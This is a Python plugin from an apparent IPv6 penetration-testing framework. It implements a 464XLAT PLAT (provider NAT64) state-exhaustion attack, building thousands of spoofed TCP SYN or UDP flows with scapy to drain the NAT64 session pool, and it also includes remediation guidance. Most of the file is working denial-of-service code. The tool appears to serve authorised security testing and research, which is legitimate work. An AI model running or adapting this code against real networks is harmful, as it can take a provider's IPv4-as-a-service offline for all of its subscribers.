"""PLAT (provider NAT64) state exhaustion via the CLAT path (survey 4 -> 3.1).

Root cause: in 464XLAT the provider side (PLAT) is a stateful NAT64, so "all of Section 3
applies to the PLAT, including provider-wide DoS through state exhaustion" (survey 4; RFC
6877 Sec 8 defers to RFC 6146 Sec 5). Traffic reaches the PLAT already translated to IPv6
by the CLAT, with a source inside the subscriber's delegated prefix. Spraying many
distinct source/port flows toward PLAT-synthesised destinations drains the PLAT pool and
knocks every IPv4aaS subscriber offline.
"""
from __future__ import annotations

import random

from scapy.layers.inet import TCP, UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class PLATExhaust(AttackPlugin):
    id = "xlat464-plat-exhaust"
    name = "464XLAT PLAT state exhaustion"
    category = "xlat464"
    aliases = ("plat-exhaust", "xlat-plat-exhaust")
    description = (
        "Spray many translated IPv6 flows (sourced in the delegated prefix) at PLAT-"
        "synthesised destinations to exhaust the provider NAT64 pool (provider-wide DoS)."
    )
    survey_ref = "4"
    rfc_refs = ("RFC 6877 Sec 8", "RFC 6146 Sec 5.3", "RFC 6888")
    efficacy = (
        "Provider-wide only where the PLAT NAT64 pool/session table is bounded and lacks "
        "per-subscriber limits (RFC 6888); needs many flows sourced in the delegated prefix."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("prefix", "PLAT NAT64 prefix (Pref64::/96)", default="64:ff9b::/96"),
            PluginOption("v4-dst", "IPv4 destination embedded in the NAT64 prefix",
                         default="8.8.8.8"),
            PluginOption("clat-prefix", "subscriber delegated prefix the CLAT sources from",
                         default="2001:db8:c1a7::/64"),
            PluginOption("proto", "flow type", default="tcp-syn", choices=["tcp-syn", "udp"]),
            PluginOption("dport", "destination port", default=443, type=int),
            PluginOption("num", "number of distinct flows to open", default=2000, type=int),
            PluginOption("gateway", "on-link next-hop (PLAT/router) IPv6 to send via",
                         default=None),
            PluginOption("router-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        prefix = ctx.opt("prefix", "64:ff9b::/96")
        dst6 = wire.embed_ipv4(prefix, ctx.opt("v4-dst", "8.8.8.8"))
        clat_prefix = ctx.opt("clat-prefix", "2001:db8:c1a7::/64")
        num = max(1, int(ctx.opt("num", 2000)))
        dport = int(ctx.opt("dport", 443))
        is_syn = ctx.opt("proto", "tcp-syn") == "tcp-syn"

        nexthop = ctx.opt("gateway") or dst6
        nmac = wire.peer_mac(nexthop, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("router-mac"))
        pkts = []
        for _ in range(num):
            src6 = wire.random_host(clat_prefix)
            sport = random.randint(1024, 65535)
            l4 = (TCP(sport=sport, dport=dport, flags="S") if is_syn
                  else UDP(sport=sport, dport=dport) / Raw(b"\x00" * 8))
            pkts.append(wire.ether_for(dst6, src_mac, nmac) / IPv6(src=src6, dst=dst6, hlim=64) / l4)
        return pkts

    def remediation(self) -> str:
        return (
            "Apply RFC 6888 CGN limits at the PLAT (per-subscriber port/state caps, rate-"
            "limit new mappings) and SAVI on the access network so delegated-prefix sources "
            "cannot be forged; monitor PLAT binding-creation rate per subscriber."
        )
